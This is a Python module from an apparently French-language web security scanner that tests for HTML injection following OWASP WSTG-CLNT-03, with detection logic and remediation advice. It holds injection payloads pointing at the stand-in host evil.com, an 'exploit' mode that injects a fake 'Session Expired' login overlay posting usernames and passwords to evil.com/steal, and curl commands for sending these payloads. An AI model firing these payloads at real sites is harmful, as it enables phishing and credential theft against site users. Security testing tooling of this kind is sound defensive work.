# modules/clnt/clnt_03.py
"""
WSTG-CLNT-03: Testing for HTML Injection
OWASP Web Security Testing Guide v4.2
Version: Production 1.0
"""

import re
import asyncio
from typing import List, Dict, Optional
import urllib.parse
import html

from modules.base import BaseModule, Vulnerability, Severity
from utils.payload_loader import load_payloads
from core.exceptions import ModuleExecutionError

class WSTG_CLNT_03(BaseModule):
    """
    Module de test des injections HTML
    Détecte si du HTML arbitraire peut être injecté
    """

    def __init__(self, target: str, config: Dict):
        super().__init__(target, config)
        self.name = "Testing for HTML Injection"
        self.wstg_id = "WSTG-CLNT-03"
        self.description = "Test for HTML injection vulnerabilities"

        # Payloads HTML
        self.html_payloads = [
        '<h1>WOMA_TEST</h1>',
        '<div>WOMA_TEST</div>',
        '<b>WOMA_TEST</b>',
        '<img src="http://evil.com/test.jpg">',
        '<iframe src="http://evil.com"></iframe>',
        '<a href="http://evil.com">Click</a>',
        '<form action="http://evil.com"><input type="submit"></form>',
        '<marquee>WOMA_TEST</marquee>',
        '<style>body { display: none; }</style>',
        '<svg onload="alert(1)"></svg>'
        ]

        # Contextes d'injection
        self.injection_contexts = [
        'html',
        'attribute',
        'comment',
        'script',
        'style'
        ]

    async def scan(self) -> List[Vulnerability]:
        """
        Mode scan - Détection des injections HTML
        """
        self.logger.info(f" Scan HTML Injection sur {self.target}")

        try:
            # 1. Trouver les points d'entrée
            entry_points = await self._find_entry_points()
            self.logger.info(f" {len(entry_points)} points d'entrée trouvés")

            # 2. Tester chaque point d'entrée
            for point in entry_points:
                await self._test_html_injection(point)

            return self.vulnerabilities

        except Exception as e:
            self.logger.error(f"Erreur lors du scan: {e}")
            raise ModuleExecutionError(self.wstg_id, str(e))

    async def exploit(self) -> List[Vulnerability]:
        """
        Mode exploitation - Injection HTML confirmée
        """
        self.logger.info(f" Exploitation HTML Injection sur {self.target}")

        confirmed = []

        for vuln in self.vulnerabilities:
            if vuln.category == 'html_injection':
                # Tester un payload de phishing
                phishing_payload = self._generate_phishing_payload()

                if hasattr(vuln, 'parameter'):
                    test_url = f"{vuln.url}?{vuln.parameter}={urllib.parse.quote(phishing_payload)}"

                    try:
                        response, status, headers = await asyncio.wait_for(self.http.get(test_url), timeout=5)

                        if 'login' in response.lower() and 'password' in response.lower():
                            vuln.confirmed = True
                            vuln.severity = Severity.CRITICAL
                            vuln.cvss = 8.5
                            vuln.manual_check = self._get_manual_verification(vuln)
                            confirmed.append(vuln)

                    except Exception as e:
                        continue

        return confirmed

    async def _find_entry_points(self) -> List[Dict]:
        """
        Trouve les points d'entrée
        """
        entry_points = []

        try:
            response, status, headers = await asyncio.wait_for(self.http.get(self.target), timeout=5)

            # Paramètres d'URL
            if '?' in self.target:
                base, query = self.target.split('?', 1)
                params = query.split('&')

                for param in params:
                    if '=' in param:
                        name, value = param.split('=', 1)
                        entry_points.append({
                        'url': base,
                        'method': 'GET',
                        'parameter': name,
                        'original_value': urllib.parse.unquote(value),
                        'type': 'url'
                        })

            # Champs de formulaire
            forms = self._extract_forms(response)
            for form in forms:
                for field in form['fields']:
                    entry_points.append({
                    'url': form['action'],
                    'method': form['method'],
                    'parameter': field['name'],
                    'type': 'form',
                    'form_data': form
                    })

        except Exception as e:
            self.logger.debug(f"Erreur recherche points d'entrée: {e}")

        return entry_points

    async def _test_html_injection(self, point: Dict):
        """
        Teste un point d'entrée pour l'injection HTML
        """
        url = point['url']
        param = point['parameter']
        method = point.get('method', 'GET')

        for payload in self.html_payloads:
            try:
                encoded_payload = urllib.parse.quote(payload)

                if method.upper() == 'GET':
                    separator = '&' if '?' in url else '?'
                    test_url = f"{url}{separator}{param}={encoded_payload}"
                    response, status, headers = await asyncio.wait_for(self.http.get(test_url), timeout=5)
                else:
                    data = {param: payload}
                    response, status, headers = await asyncio.wait_for(self.http.post(url, data=data), timeout=5)

                # Vérifier si le payload est reflété sans encodage
                if self._is_html_injected(response, payload):
                    vuln = Vulnerability(
                    id=f"{self.wstg_id}-INJ-{len(self.vulnerabilities)+1}",
                    name="HTML Injection",
                    description=f"Parameter '{param}' allows HTML injection",
                    severity=Severity.HIGH,
                    cvss=7.5,
                    url=url,
                    parameter=param,
                    method=method,
                    payload=payload[:50],
                    evidence=self._extract_html_context(response, payload),
                    solution=self._get_html_injection_solution(),
                    references=[
                    "https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/11-Client_Side_Testing/03-Testing_for_HTML_Injection"
                    ]
                    )
                    self.vulnerabilities.append(vuln)
                    break

            except Exception as e:
                continue

    def _is_html_injected(self, response: str, payload: str) -> bool:
        """
        Vérifie si le payload HTML est injecté sans encodage
        """
        # Vérifier si le payload est présent textuellement
        if payload in response:
            return True

        # Vérifier les versions encodées
        encoded_payload = html.escape(payload)
        if encoded_payload in response:
            return False # Encodé donc pas vulnérable

        # Vérifier les balises
        tag_match = re.search(r'<[a-z]+[^>]*>', payload)
        if tag_match:
            tag = tag_match.group(0)
            if tag in response:
                return True

        return False

    def _extract_html_context(self, response: str, payload: str) -> str:
        """
        Extrait le contexte HTML autour du payload
        """
        index = response.find(payload)
        if index != -1:
            start = max(0, index - 50)
            end = min(len(response), index + len(payload) + 50)
            return response[start:end]

        return response[:200]

    def _generate_phishing_payload(self) -> str:
        """
        Génère un payload de phishing
        """
        return '''
        <div style="position: absolute; top: 0; left: 0; width: 100%; height: 100%; background: white; z-index: 9999;">
        <h1>Session Expired</h1>
        <p>Please login again:</p>
        <form action="http://evil.com/steal" method="POST">
        <input type="text" name="username" placeholder="Username"><br>
        <input type="password" name="password" placeholder="Password"><br>
        <input type="submit" value="Login">
        </form>
        </div>
        '''

    def _extract_forms(self, html: str) -> List[Dict]:
        """
        Extrait les formulaires du HTML
        """
        import re
        forms = []

        form_pattern = r'<form.*?</form>'
        input_pattern = r'<input.*?>'

        for form_html in re.findall(form_pattern, html, re.DOTALL | re.IGNORECASE):
            method_match = re.search(r'method=["\'](.*?)["\']', form_html, re.IGNORECASE)
            action_match = re.search(r'action=["\'](.*?)["\']', form_html, re.IGNORECASE)

            fields = []
            for input_html in re.findall(input_pattern, form_html, re.IGNORECASE):
                name_match = re.search(r'name=["\'](.*?)["\']', input_html, re.IGNORECASE)
                if name_match:
                    fields.append({'name': name_match.group(1)})

            forms.append({
            'action': action_match.group(1) if action_match else self.target,
            'method': method_match.group(1).upper() if method_match else 'GET',
            'fields': fields
            })

        return forms

    def _get_html_injection_solution(self) -> str:
        """
        Retourne la solution pour les injections HTML
        """
        return """
        Pour corriger les injections HTML:

        1. Échappement HTML:
        - Convertir < en &lt;
        - Convertir > en &gt;
        - Convertir " en &quot;
        - Convertir ' en &#39;

        2. Validation des entrées:
        - Liste blanche des balises autorisées
        - Supprimer les balises dangereuses (<script>, <iframe>, etc.)

        3. Content Security Policy:
        - Restreindre les sources de contenu
        - Interdire les scripts inline

        4. Utiliser des frameworks avec auto-escape:
        - React (JSX échappe automatiquement)
        - Angular (sanitization intégrée)
        - Vue.js (échappement automatique)
        """

    def _get_manual_verification(self, vuln: Vulnerability) -> Dict:
        """
        Génère les instructions de vérification manuelle
        """
        return {
        'title': "Vérification manuelle - HTML Injection",
        'steps': [
        f"1. Accédez à: {vuln.url}",
        f"2. Dans le champ {vuln.parameter}, injectez: <h1>TEST</h1>",
        "3. Si 'TEST' apparaît en gros titre, l'injection est confirmée",
        "4. Testez avec <iframe src='http://evil.com'></iframe>",
        "5. Vérifiez si les balises sont encodées ou interprétées"
        ],
        'tools': f"""
        # Test basique
        curl "{vuln.url}?{vuln.parameter}=<h1>TEST</h1>"

        # Test iframe
        curl "{vuln.url}?{vuln.parameter}=<iframe src='http://evil.com'></iframe>"

        # Test phishing
        curl "{vuln.url}?{vuln.parameter}=$(echo -n '{self._generate_phishing_payload()}' | jq -sRr @uri)"
        """
        }
